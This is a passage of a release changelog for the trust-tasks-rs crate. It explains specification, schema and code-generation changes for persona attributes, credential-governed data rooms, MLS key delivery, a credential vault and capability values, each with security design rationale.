  time" into "once per login", which is the whole of what the requirement asks
  for.

  ## Also: whoami reports capabilities

  Effective, not stored — the question is "what may I do", and an entry that
  narrows nothing means everything its role implies.

  Without it a client seeing only roles and scopes cannot tell whether a caller
  holds a capability its role does not imply, so it must either refuse a caller
  the service would honour or offer every action and let the service refuse.
  Both are live problems: the console does the former today.

  The persona conventions state the rule this sits under — **a response may name
  identity; it may not carry identity.** whoami answers what a producer may do,
  never who they are made of.



## [0.18.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.18.0...trust-tasks-rs-v0.18.1) — 2026-09-06


### Documentation

- **persona**: Say why a context-local value carries no provenance ([#374](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/374))

`persona/local/profile/put/1.0`'s inline entry is `{type, valueType, value,
  label?}` — narrower than a pool profile's inline entry, which also carries
  `provenance` and requires it. The spec explains the missing `ref`, pinned
  and override forms at length and says nothing about this one, so the reader
  is left to decide whether it is a rule or an oversight.

  It is a rule, and a load-bearing one. A `credentialBacked` provenance names
  a `credentialId` and a `claimPath`, and a value authored inside a context
  has nowhere to put either — so a context-local value is self-asserted by
  construction, and that is what a maintainer must present it as. It is the
  same boundary the missing reference forms enforce, one member along: those
  stop a context-authored object acquiring pool *reach*, this stops it
  acquiring an issuer's *authority*, asserting that a value is attested when
  no credential was ever checked, over a value the issuer never saw.

  Written down because the absence is doing work that only its author can
  currently see. An implementer meeting a required `provenance` in the
  disclosure response and no way to supply one from a local profile has to
  invent an answer; and the next reader, finding a member here that its
  sibling has, could reasonably conclude it was forgotten and add it — which
  would be a privilege escalation dressed as a convenience.

  Prompted by implementing it: OpenVTC/verifiable-trust-infrastructure#1268
  had to supply `SelfAsserted` at the mapping boundary with the reasoning in
  a code comment, which is the wrong place for a rule every implementation
  needs.

  No schema change — a description, one normative sentence, and the
  regenerated doc comments. Bindings conformance: 403 specs against 403 TS and
  398 Rust modules, all agree.



## [0.18.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.17.10...trust-tasks-rs-v0.18.0) — 2026-09-06


### Fixed

- **persona**: A resolved profile entry is not a pool record ([#370](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/370))

* fix(persona)!: a resolved profile entry is not a pool record

  `persona/profile/get/1.0` types each entry of its `resolved` array as the
  shared `Attribute` — the pool record shape, which requires `attributeId`,
  `version` and `updatedAt`.

  An `inline` profile entry has none of the three. It is a value the holder
  keeps in one profile and nowhere else, so there is no pool attribute to
  have an id, a version or a last-write time; that is the entire reason
  inline exists. The response therefore cannot describe a profile containing
  one, and a maintainer implementing it is left choosing between two
  dishonest answers: synthesise an `attributeId`, which is a false claim
  about where a value lives, or omit the entry, which returns a profile that
  appears to present less than it does — the failure this family is built to
  prevent.

  Found by an implementation driving `profile/get` end to end. It is the
  second defect of this shape in the persona family, after #367, and both
  have the same cause: a *projection* borrowing the shape of the *record* it
  projects from. They are not the same thing, and the difference shows up
  exactly where the projection carries something the record cannot.

  So `resolved` gets its own definition. `ResolvedClaim` requires `type`,
  `valueType` and `provenance` — everything a projection always has — and
  makes the three pool members optional, where their absence now says "this
  value is inline". Their presence stays informative: `version` beside a
  pinned entry is what lets a holder see that a profile is frozen at v3
  while the pool has moved on.

  A new normative requirement says the rest out loud: return every entry
  including inline ones, never omit an entry you cannot fully describe, and
  never synthesise an identifier for a value that has none.



## [0.17.10](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.17.9...trust-tasks-rs-v0.17.10) — 2026-09-05


### Specifications

- **persona**: Attribute.value is OPTIONAL, so the default listing is representable ([#367](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/367))

The schema required `value` while its own description said the member is
  absent in two situations. That contradiction made the DEFAULT path of
  persona/attribute/list unrepresentable: `includeValues` defaults to false
  precisely so a picker can render the pool without decrypting every fact in it,
  and a maintainer taking that path had to choose between disclosing every value
  in bulk and emitting a non-conformant response.

  The same contradiction blocked the other documented case — a credential-backed
  value that could not be re-derived, which is returned carrying `stale` so the
  holder learns a claim has stopped being presentable rather than seeing a pool
  that looks smaller than it is.

  Found by a conformance witness in verifiable-trust-infrastructure while wiring
  the family: the witness for the default listing would not round-trip. Which is
  what witnesses are for — the defect was in the schema, not the implementation,
  and nothing else would have caught it before the first non-disclosing read
  went out.

  Both bindings regenerated; conformance checks 403 specs against 403 TypeScript
  and 398 Rust modules.



## [0.17.9](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.17.8...trust-tasks-rs-v0.17.9) — 2026-09-05


### Added

- **persona**: A holder's own identity, composed once and disclosed under control ([#360](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/360))

* feat(persona): attribute pool — shared schema and attribute/put

  First slice of the persona family: the holder's own identity attributes,
  agent-scoped above the context boundary.

  The shared schema carries the family's load-bearing definitions — the three
  provenance kinds, the four profile-entry forms, the proof-rung ordering, and
  the two-scope rule that keeps a context-scoped caller from reading the pool.

  attribute/put establishes the pattern: holder-authorized and unscoped,
  value validated against its declared type, credential-backed provenance
  resolved at write time so an attribute cannot read back stale forever, and an
  advisory correlation count returned on the write so a builder can warn while
  the holder is still composing.

- **rooms/owner**: Transfer and claim, so a room outlives one person ([#359](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/359))

§10 of the data-rooms design was the last part with no specification.
  Ownership there is load-bearing for liveness, not just administration: a
  room's owner is its sole committer, so a room with no reachable owner
  cannot advance an epoch, cannot be renewed, and lapses to read-only. One
  person becoming unreachable ends a shared space.

  Two tasks, not one with a flag. They end the same way and differ in
  everything else - who initiates, what authorizes, and whether the room
  has to have lapsed. Collapsing them would mean either a transfer that
  waits for a lapse or a claim that works while the owner is still
  renewing, and both are wrong.

  There is deliberately no nominate task. A nomination is a credential the
  room issues and the claimant presents, the same shape as an invitation
  and for the same reason: a host keeping a roster of successors would hold
  part of the room's authority structure, and the room could no longer move
  hosts without rebuilding it. The consequence is that 'no successor' and
  'the successor has not claimed yet' are the same observation to a host -
  which is fine, because both resolve identically when retention runs out.

  A claim is an ACT, never an automatic promotion, and that is not
  ceremony. An automatic one is an ownership change nobody performed: no
  actor to audit, no moment to point at, and an owner who returns finds the
  room changed hands with no event to examine.

  Three conditions, all required, each closing a different route to a
  takeover: a nomination the room itself issued naming this claimant; the
  room dormant rather than merely lapsed, so the grace window has passed
  and the owner has had their notice; and the claimant already a member,
  because a successor who cannot commit inherits a room they cannot renew.

  Renewing cancels a pending claim, and that is the property worth
  noticing: the defence against a hostile claim is the same act as ordinary
  use. An owner who was merely away fixes it by doing what they would have
  done anyway - nothing revoked, no dispute raised.

  Transfer requires the incoming owner to be a member for the same reason.
  Handing someone a room they cannot renew looks like success and produces
  a room that lapses on schedule a year later with nobody able to save it.

  Three things the Security sections say plainly. A transfer does NOT
  remove the outgoing owner - they keep whatever their credentials confer,
  usually still admin, so handing over and leaving are two more acts. Every
  credential stays valid because the room's identifier does not change,
  which is the whole reason a room has an identifier of its own rather than
  borrowing its owner's. And the host is not an arbiter: it records what an
  authorized party told it, and ownership of an identifier is settled by
  whoever controls that identifier, not by a service that stores
  ciphertext.



### Documentation

- Base every example on the registered acl/change-role task ([#356](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/356))

SPEC.md, both READMEs, the loopback example and the framework unit tests
  all illustrated themselves with `kyc-handoff/1.0`, a slug that has never
  been registered. Three consequences, in increasing order of cost:

  - `https://trusttasks.org/spec/kyc-handoff/1.0` is a live URL in the
    Abstract and in five worked examples. It resolves — the registry site
    serves the SPA for any /spec/ path — and rendered `acl/change-role`,
    the alphabetically first entry, because SpecPage fell back to
    `TT_TASKS[0]` for an unresolvable slug. A reader following the URL in
    §1 got a complete, confident page for a different task.
  - No example could be checked against anything. The build validates every
    fenced JSON block against the framework envelope schema; a payload
    naming a slug with no schema was structurally unverifiable.
  - The `trust-task-error` extended-code example was non-conforming: it
    answered an ACL request with a `kyc-handoff:`-namespaced code, which
    §8.5 forbids in the same breath as it defines namespacing.

  Everything now names `acl/change-role/0.1`, whose payloads validate
  against its published schema, whose error codes are the two it declares,
  and whose REQUIRED `proof` the examples honour. Appendix A is reproduced
  from that registry entry rather than invented. The framework parser tests
  that used the slug as an arbitrary string now use real ones —
  `trust-task-discovery` and `trust-task-control` where a single-segment
  slug is the point.

  SpecPage is strict as a result: an unregistered slug, or a known slug at
  an unknown version, renders a not-found page offering the versions that
  do exist, the way BindingSpecPage and CeremonyPage already did. The
  lookup moved into a hook-free wrapper so a route that stops resolving
  unmounts the detail view rather than changing a mounted component's hook
  count.

  SPEC.md is also maintained canonically at trustoverip/dtgwg-trust-tasks-spec;
  the matching change lands there in parallel.



### Fixed

- **rooms/owner**: A host cannot see the MLS group, so stop implying it can ([#361](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/361))

Both tasks required a host to check that a party is a member of the
  room's group. A host holds no roster and no group state, so neither check
  was implementable as written. Found while starting the implementation,
  which is what implementation is for.

  claim now carries a presentation. The host has exactly one membership
  signal available - the VMC the room itself issued - and the claim payload
  did not ask for it, so condition 3 was unimplementable and the claimant's
  own standing went unverified. It is now required, and it is the same
  presentation every other room task carries.

  The spec is also exact about what that proxy is worth: a party removed
  from the MLS group while still holding an unexpired VMC would pass. That
  gap closes by revoking the credential, which is the room's job, not the
  host's. Better said than implied.

  transfer moves the obligation to the party who can discharge it. The
  incoming owner is not the one making the request, presents nothing, and
  may be someone the host has never seen - so 'MUST refuse if not a member'
  asked a host to judge a third party from no evidence. The requirement is
  now on the transferring owner, who can see the group; a host that can
  independently establish non-membership MAY still refuse, and one that
  cannot MUST NOT invent a check or treat its own ignorance as evidence.

  That last point is the same boundary the rest of the family draws,
  arriving from an unfamiliar direction: a host verifies what is presented
  to it, and a claim about a third party is not that.



## [0.17.8](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.17.7...trust-tasks-rs-v0.17.8) — 2026-09-04


### Added

- **rooms/keys**: How a group reaches a key-holding agent ([#355](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/355))

rooms/keys/open assumes something nothing specified: that a key-holding
  agent HAS the room's MLS group. An oracle that opens records cannot open
  anything until a group arrives, and nothing said how one does. Three
  tasks, because there are three distinct steps with three distinct
  authorization stories.

  key-package - the joining side mints. Per room, never reused across
  rooms: a KeyPackage is a stable public identifier, so the same one
  offered to two rooms tells anyone who sees both that one party is in
  both, which is the linkage a private room exists to deny arriving
  through the door rather than the wall. The mint is not free either - the
  recipient retains the private half against a Welcome that may never
  come - so a key-holder should require an invitation and bound how long
  it keeps an unused one.

  welcome - the owner delivers, and the INVITATION is what makes it
  acceptable. A Welcome carries a group's secrets; anyone able to reach a
  key-holder could otherwise push group state into it. Joining a room is
  already a two-party act and the VIC is already the consent artefact, so
  this is where that consent stops being ceremonial. A recipient with no
  matching unconsumed invitation MUST refuse, and MUST consume it on
  success. Joining twice is refused rather than merged: two group states
  for one room is a condition nothing downstream can resolve, and choosing
  wrong returns 'did not open' for a record the member can plainly see.

  commit - the half that is easy to forget and impossible to omit. A
  Welcome gets an agent in once; commits keep it there, and an agent that
  misses one is stuck at its last epoch and can open nothing sealed after
  it - surfacing as 'this record does not open', which reads like
  corruption rather than a missed message. Strictly in order: a replay is
  success with the epoch unchanged (a retry that failed would make every
  unreliable transport a liveness problem), a gap is refused with the
  recipient's actual epoch so the sender resumes rather than guesses. The
  epoch is in the payload rather than parsed out of the commit so a
  recipient can tell replay from gap before doing cryptographic work on a
  message it may not want.

  Two things stated rather than left to be discovered.

  Fan-out is O(n). MLS's logarithmic property is the SIZE of a commit, not
  the number of recipients. On open and attributed a host may carry them;
  on private it must not, and the owner fans out directly - so on that tier
  membership changes need the owner online. That is a real cost of the
  private tier and it belongs in the specification.

  Routing a Welcome discloses membership. Whoever carries it learns that
  this key-holder is joining this room, which is exactly what a private
  room withholds - so on that tier the host is off the path entirely
  rather than trusted not to look. Same rule, same reason, as the
  invitation itself.

  Who may commit is decided inside the group: a recipient verifies against
  the group state it already holds, never from an access-control list of
  its own. And none of this is authorization - holding a group's keys lets
  an agent decrypt; what it may DO comes from the room's authority
  credentials, checked separately.

- **rooms/records/curate**: A member changes a record's standing ([#354](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/354))

A data room could be written to and read from, and a member who had put
  something in it by mistake had no answer. The rooms family had no way to
  demote, retract, restore or pin a record.

  Separate from rooms/records/put for two reasons, and the second is the
  load-bearing one.

  A record's standing is not its content. On an attributed or private room
  a host cannot read what it stores, so 'replace this record with the same
  content marked deprecated' would make the member re-seal and re-upload a
  body the host already holds, for a change that says nothing about the
  body. Curation carries no content in either direction.

  And curate is its own authority action, deliberately not implied by
  write: deciding what a room's shared knowledge is worth is a different
  grant from the ability to add to it. A community can hand an agent write
  - let it record what it learns - without handing it the standing to
  demote what a person wrote.

  Retraction is a tombstone, not an erasure. A host MUST drop the body and
  MUST keep the key, version and epoch: dropping the body is what the
  member asked for, and keeping the rest is what makes incremental sync
  converge - a caller that never saw the tombstone resurrects the record on
  its next full rebuild, which is why list returns them. active is refused
  for a retracted record rather than reporting a success that restored
  nothing.

  Permanent removal is out of scope on purpose. It breaks convergence for
  every caller that has not synchronised past the tombstone, so it belongs
  to a host's retention lifecycle and not to a member's curation verb.

  Curation assigns a new version. A demotion others are expected to
  converge on is a change like any other, and one that left the version
  alone would be invisible to every sinceVersion watermark in the room.

  pinned is orthogonal to status - 'what matters here' and 'is this still
  current' are different questions, and a room may well want its superseded
  canonical decision kept in view.

  The Security section says plainly that a retraction is not a deletion and
  that a surface presenting it as erasure is making a promise the protocol
  does not keep; and that curate is a censorship surface, which is exactly
  why it should not arrive as a side effect of being able to write.



### Specifications

- **device**: Register roomPresent and roomOpen capabilities ([#351](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/351))

The rooms/keys oracle pair ([#349](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/349)) says an implementation checks whatever
  authorization the principal granted, and leaves the shape of that grant
  to the implementation. Where it is a device capability, there should be a
  registered value rather than a private one per implementation - that is
  what the shared Capability enum is for, and both values are additive, so
  a consumer that does not recognise one ignores it.

  Two values, not one. Producing a presentation and decrypting a record are
  different powers: an agent that indexes a room should not thereby be able
  to read it.

  Both are separate from sign. An agent that may ask for a scoped,
  audience-bound presentation is not thereby an agent that may sign
  anything at all with its principal's key - and gating either task on the
  generic signing oracle would grant strictly more than it needs, which is
  the opposite of what an oracle is for.

  Each spec's Consent/purpose section now names its value, since that is
  where an implementer reading the task will look.



## [0.17.7](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.17.6...trust-tasks-rs-v0.17.7)


### Added

- **rooms**: `rooms/keys/{open,present}` — the oracle pair that lets an AI agent use a data
  room without holding its principal's keys or credentials.

  `open` decrypts one sealed record and returns the plaintext; `present` produces a
  presentation for one operation. **Neither returns key material or credentials**, and that
  is the whole design rather than a detail: an agent runs on a general-purpose machine, and
  a key-release call would leave it holding — indefinitely — material belonging to every
  other member of the room.

  Two properties follow that key release cannot offer. Revoking the agent actually revokes
  it, because there is nothing else for it to keep. And the blast radius of a compromised
  agent is bounded by time rather than by the lifetime of a key it was given.

  `present` requires `action`, so a presentation is scoped to what it was asked for; an
  implementation minting one that covers every action has handed the caller its principal's
  whole standing, which is what attenuation exists to prevent.

> Additive: new modules and types, nothing removed or reshaped, so a patch bump.


## [0.17.6](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.17.5...trust-tasks-rs-v0.17.6)


### Added

- **rooms**: A new top-level `rooms/*` family — `create`, `records/{put,get,list}`,
  `epoch/mint`, and a `_shared` schema carrying the visibility ladder, the authority
  presentation and the sealed-record envelope.

  A **data room** is a shared space whose access is governed by credentials the room itself
  issues. The property distinguishing this family from every other stored-data task here is
  that **a host never consults a member list of its own** — which is why the family is
  top-level rather than under a service prefix. Any host that speaks it can host any room,
  and a room moves between hosts without a credential being reissued.

  Three rules are wire commitments from this first version, because retrofitting any of them
  would break every verifier:

  - **The whole authority chain is presented, leaf first, capped at 8.** A host must never
    dereference a link's `parent`: resolving over the network would make verification depend
    on availability, turn an identifier into a request the host can be induced to make
    against an address the *producer* chooses, and signal credential use to whoever hosts it.
  - **A `private` room presentation must carry `subjectBinding`** — proof that the membership
    credential and the authority chain's leaf describe the same subject. Without it two
    parties pool credentials and verify as one party holding both.
  - **Reads present exactly as writes do**, and a `private` room requires no host session.
    Authorizing reads by session would log a member identifier on every access, and a period
    of such logs reconstructs the membership the tier exists to withhold.

> **Patch, not a leading-component bump.** New spec families add modules and
> types; the generated tree carries no enum over slugs or families for a consumer
> to match exhaustively, so nothing existing stops compiling. A leading-component
> bump here would be a workspace event — seven crates pin `trust-tasks-rs = "0.17"`
> and would each need moving and releasing — for a change that breaks nobody.

- **device**: Four `Capability` values the registry was missing. `sign-trust-task`
  and `credential-write` were already served by the reference implementation
  without ever reaching the schema; `memory-read` and `memory-write` are new,
  and split a gate that was previously binary — before them, any consumer that
  could reach a trust context could also rewrite every memory in it, so there
  was no way to grant an agent read-only access to a person's memory. Added to
  both published shapes in each one's own convention: `device/_shared/0.1`
  (kebab-case) and `device/_shared/0.2` (camelCase).

> **Additive, and still a call-site break.** The generated `Capability` is a
> plain Rust enum, so four new variants make every exhaustive `match` on it
> non-exhaustive. Consumers that match with a wildcard arm are unaffected;
> consumers that enumerate need one edit each. Patch bump per this crate's
> versioning rule (the wire format is unchanged and older documents still
> parse), but worth reading before upgrading.
>
> The schema description now also states the rule consumers should already have
> been following: an unrecognised capability value is **ignored**, never treated
> as conferring anything, and never a reason to reject the whole binding.


## [0.17.5](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.17.4...trust-tasks-rs-v0.17.5)


### Added

- **device**: Four `Capability` values the registry was missing. `sign-trust-task`
  and `credential-write` were already served by the reference implementation
  without ever reaching the schema; `memory-read` and `memory-write` are new,
  and split a gate that was previously binary — before them, any consumer that
  could reach a trust context could also rewrite every memory in it, so there
  was no way to grant an agent read-only access to a person's memory. Added to
  both published shapes in each one's own convention: `device/_shared/0.1`
  (kebab-case) and `device/_shared/0.2` (camelCase).

> **Additive, and still a call-site break.** The generated `Capability` is a
> plain Rust enum, so four new variants make every exhaustive `match` on it
> non-exhaustive. Consumers that match with a wildcard arm are unaffected;
> consumers that enumerate need one edit each. Patch bump per this crate's
> versioning rule (the wire format is unchanged and older documents still
> parse), but worth reading before upgrading.
>
> The schema description now also states the rule consumers should already have
> been following: an unrecognised capability value is **ignored**, never treated
> as conferring anything, and never a reason to reject the whole binding.

## [0.17.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.17.3...trust-tasks-rs-v0.17.4) — 2026-09-01


### Added

- **vta**: Propose vta/credentials/list, so an issuer can see what it issued ([#342](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/342))
- **vtc**: A task that returns a member's credential bodies ([#341](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/341))
- **vault**: Specify the vault/credentials family from its implementation ([#338](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/338))

* feat(vault): specify the vault/credentials family from its implementation

  Eight tasks — receive, query, get, archive, unarchive, delete, restore,
  purge — are dispatched by `vta-sdk` and driven by `pnm cred-vault`, and none
  of them has an entry under `specs/`. The registry generates no bindings for
  what it does not know about, so every TypeScript consumer that wants the
  holder-side credential store has to hand-transcribe the shapes out of the
  Rust: a copy that drifts, silently, in the direction of whatever the reader
  guessed.

  This writes the family down. The shapes are read out of the implementation
  rather than invented, so `status: draft` is honest — the aim is to stop the
  contract being recoverable only by reading someone's service code, not to
  foreclose the working group changing it.

  Three properties the implementation enforces and prose has to carry, because
  a consumer that misses them writes something unsafe that still validates:

  - **Query refuses an unconstrained filter.** An empty filter returns the shape
    of the holder's whole life — every community, every role, every issuer. A
    consumer granted read access to answer one question does not thereby acquire
    the right to ask all of them, and `includeArchived` / `includeDeleted` are
    modifiers that deliberately do not satisfy the ≥1-filter rule.
  - **Descriptors never carry the body.** Query enumerates, get discloses, and
    they are separate tasks so the far narrower act of reading credential
    contents stays separately authorised and separately recorded. `get` is the
    only member of the family declaring `discloses: secret`.
  - **Not-found and not-yours give the same answer.** Distinguishing them lets a
    consumer map another context's vault one identifier at a time.

  Validity and archival lifecycle are documented as orthogonal, because they
  are: a credential can be `valid` and `archived`, or `revoked` and `active`,
  and a consumer that collapses the two axes mis-renders its own wallet.

  Two constraints found while writing these, both worth knowing:

  - A top-level `anyOf` is not usable in this registry. typify renders it as an
    untagged enum the generated example cannot deserialize into, and
    json-schema-to-typescript widens the type to an index signature — which
    would have let TS consumers write payloads that typecheck and then fail
    validation. Query's ≥1-filter rule is therefore stated as a requirement on
    the maintainer with its own error code, and the spec says why rather than
    leaving the absence to look like an oversight. No other spec in the registry
    uses a top-level `anyOf`.
  - `default` on a boolean breaks the generated round-trip test: typify
    materialises the value, and the example no longer matches itself. Defaults
    are stated in prose here, matching the registry's existing specs.

  Every spec carries `payload.invalid-examples.json`, so the negative space is
  tested rather than assumed — including fixtures for the enumeration shapes and
  for a consumer trying to declare a `purpose` that the maintainer derives.

  Found while building a browser-based VTA management console, whose
  credentials pane currently renders an explicit "this waits for the bindings"
  notice rather than hand-copying these shapes.



## [0.17.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.17.2...trust-tasks-rs-v0.17.3) — 2026-08-28


### Added

- **consent**: Specify consent/approve-request/0.1 with proof REQUIRED ([#331](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/331))

The prompt an agent's home service pushes to a designated approver, asking a
  human whether the agent may act on one conversation. It was already being
  sent — by OpenVTC's VTA, over DIDComm to the approver's device — with no
  published schema on either side and no registry page a second
  implementation could work from.



## [0.17.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.17.1...trust-tasks-rs-v0.17.2) — 2026-08-28


### Fixed

- **codegen**: Carry unevaluatedProperties strictness into the generated type ([#327](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/327))

* fix(codegen): carry unevaluatedProperties strictness into the generated type

  A specification that reuses a shared definition and adds members of its own
  has exactly one way to close the result: `unevaluatedProperties` at the
  outer level. `additionalProperties` cannot do it — both keywords are
  evaluated against the whole instance from within the subschema that declares
  them, so one inside either the shared definition or the composing schema
  rejects the other's members. That is why `credentials/_shared/0.2`'s
  `IssuedCredentialBase` is deliberately left open and
  `vta/credentials/issue/0.2` closes over it.

  typify does not model `unevaluatedProperties`. It flattens the `allOf` into
  a single struct carrying every member — the right shape — but emits no
  `deny_unknown_fields`, because it maps only `additionalProperties: false`.
  The generated type is then more permissive than the schema it came from: a
  validator rejects an unknown member, the Rust type silently accepts it.

  `issue/0.1` closes with `additionalProperties` and generates
  `#[serde(deny_unknown_fields)]`. `issue/0.2` says the same thing the only
  way a composition can, and generated nothing. That is a silent weakening
  across a version bump whose whole purpose was to stop the two definitions
  drifting.

  This flattens the composition before typify sees it, so the strictness
  survives. The struct is unchanged; only the attribute is added.

  Two things it deliberately does not do:

  - It runs after `raw` is captured, so `PAYLOAD_SCHEMA` still carries the
    published `allOf` + `unevaluatedProperties` text. Runtime validation is
    against the real schema, not this rewrite.
  - It declines any composition whose members are not plain object schemas —
    a nested combinator, an `if`/`then`, a member that closes itself, an
    unresolvable `$ref`. The merge would not be sound there, and a wrong
    `deny_unknown_fields` rejects valid documents, which is worse than the
    permissiveness it would fix.

  Only `vta/credentials/issue/0.2` uses the pattern today, so the regenerated
  output is one file. It is the composition style the registry is moving
  toward, which is why it is worth fixing at the generator.



## [0.17.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.17.0...trust-tasks-rs-v0.17.1) — 2026-08-27


### Added

- **rs**: Index the consumer policy by Type URI, not just the schema ([#321](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/321))

`schema_index` exists, in its own words, "for consumers that dispatch on the
  URI". Such a consumer holds a `TrustTask<serde_json::Value>` and has no `P`, so
  it cannot reach `TrustTask::enforce_spec_policy` — the one API that applies the
  flag-driven §7.2 checks. The index handed it the schema and stopped there, so
  the only way to enforce recipient-REQUIRED, proof-REQUIRED, audience binding or
  §7.3 item 17's issuedAt-REQUIRED was to hand-maintain a URI → payload-type
  table. That is a second source of truth for data this file already generates,
  and it goes stale the first time a spec is added.

  `spec_policy_for(type_uri) -> Option<SpecPolicy>` closes that, emitted from the
  same loop as `schema_for` so the two cannot drift.

  `SpecPolicy` is a value, not four public constants, because the point is to
  share the *checks* rather than re-apply them. `TrustTask::enforce_spec_policy`
  and `enforce_audience_binding` now delegate to `SpecPolicy::enforce`, so the
  typed path and the URI-keyed path are one implementation. A new flag-driven
  rule added to `enforce` reaches both; there is no second copy to forget.



### Fixed

- **specs**: Provision/integration/0.3's response could never validate ([#324](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/324))

The 0.2 → 0.3 change renamed the bundle digest from a bare-hex `digest` to a
  multibase `digestMultibase`. It moved the member in `properties` and left
  `digest` behind in `required`.

  The object also declares `additionalProperties: false`, so the two rules
  contradict: a document MUST carry `digest`, and `digest` is not a member it may
  carry. No response can satisfy the schema, which makes the whole 0.3 response
  side unusable — and 0.3 is the version a consumer moves to for the multibase
  digest in the first place.

  The codegen then compounded it. A `required` entry with no property schema has
  no type to read, so `trust-tasks-rs` emitted

      pub digest: ::serde_json::Value,

  a required, untyped field. The generated Rust type demanded a member the schema
  forbade, so the two halves of the same release disagreed about the wire form.
  Both are correct now: `digest` is gone from `required`, and the regenerated type
  carries `digestMultibase` as the optional member the spec describes.

  Nothing caught it because every existing shape check reads one keyword at a
  time — `required` is checked for presence, `properties` for casing and bounds,
  `additionalProperties` for being declared at all. The contradiction only exists
  between them.

  So the guard is added at that level: for any object closed by
  `additionalProperties: false`, every name in `required` must appear in
  `properties`. It runs over the whole registry — 349 specs — and this was the
  only instance. Restricted to `additionalProperties: false` deliberately: under
  `unevaluatedProperties` an `allOf` branch may legitimately supply the member,
  and failing those would punish exactly the composition the registry is moving
  towards.



## [0.17.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.14.0...trust-tasks-rs-v0.17.0) — 2026-08-27


### Added

- **specs**: Require issuedAt on every live consequential spec, and make the §7.3 item 17 floor fatal ([#302](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/302))

* spec: make the §7.3 item 17 freshness floor a hard failure

- **rs**: Make SPEC §7.3 item 17's issuedAt MUST expressible ([#300](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/300))

Framework 0.5.0's §7.3 item 17 says a Trust Task specification defining a
  consequential Trust Task MUST require the `issuedAt` member, raising §4.2's
  SHOULD to a MUST for documents conforming to it. There was no way to declare
  that: the meta-schema had `proofRequirement` for the `proof` envelope member
  and nothing equivalent for `issuedAt`, so the MUST was unexpressible and none
  of the 209 consequential specs in the registry could comply.

  Adds `issuedAtRequirement` to the front-matter meta-schema, modelled on
  `proofRequirement` — same two forms (a single `requirement`, or a per-variant
  `request`/`response` pair), same enum, same `rationale`. It governs an envelope
  member, admits a per-variant reading because request and response are relied on
  differently, and reading one declaration now teaches the other.

  Declared rather than derived, with the derived floor checked and reported:

    * `sideEffects` and `exposure` are DESCRIPTIVE (§7.3 items 13/14). Deriving
      `issuedAt`-REQUIRED from them would mean that correcting `sideEffects.level`
      from `none` to `mutating` for accuracy silently changed which documents
      every consumer of that spec must reject.
    * §2 makes the *handler* authoritative for consequentiality, not the front
      matter — so a value computed from the front matter would enforce something
      the front matter does not authoritatively state.
    * A non-consequential spec may legitimately require `issuedAt` anyway; a
      derived-only mechanism cannot express that.
    * Deriving would flip 209 specs' wire behaviour in one commit, invisibly.

  So the build derives the floor instead of substituting for the declaration.
  `npm run validate` prints a `Freshness floor (§7.3 item 17)` line counting the
  consequential specs that have not declared it (currently 0/209), *fails* on a
  spec that declares something weaker than REQUIRED, and escalates the undeclared
  case to a hard error under `TT_STRICT_ISSUED_AT=1` — the ratchet that becomes
  the default once the registry has caught up.

  Enforcement reaches consumers the same way `IS_PROOF_REQUIRED` does:

    * `Payload::IS_ISSUED_AT_REQUIRED` (Rust) and `SpecPolicy.isIssuedAtRequired`
      (TypeScript), emitted per variant by both generators from the front matter.
    * `TrustTask::enforce_spec_policy` / `enforceSpecPolicy` reject a document
      with no `issuedAt` as `malformedRequest`. Not `expired`: §8.3 defines no
      dedicated code, `expired` names a document that was once acceptable, and
      §7.2 item 13 already uses `malformedRequest` for the other freshness
      rejections.
    * The trait constant has a default of `false`, so hand-written impls — the
      crate's own `trust-task-error`, hand-modelled in `error.rs` because it is
      in the codegen's SKIP_SLUGS, and every downstream impl — keep compiling.
    * `check-bindings` compares the new key across front matter, Rust and
      TypeScript, so the two languages cannot drift on it.

  Distinct from `FreshnessPolicy::require_issued_at`, which is a *consumer's*
  own posture applied to every document it sees. This is the *specification's*
  requirement, published in the registry and not the consumer's to relax.

  No specification declares `issuedAtRequirement` yet — that is a follow-up,
  spec by spec. The generated Rust tree is therefore byte-identical (the const is
  emitted only on override) and the generated TypeScript gains one
  `isIssuedAtRequired: false` line per policy object. Nothing that was accepted
  before is rejected now.

  Also documents the declaration in CONTRIBUTING-SPECS.md, and teaches
  `npm run new-spec` to emit it on a scaffold whose declared classes make the
  task consequential.



### Changed

- **versioning**: Release the trust-tasks-rs-exposing crates in lockstep ([#315](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/315))


### Fixed

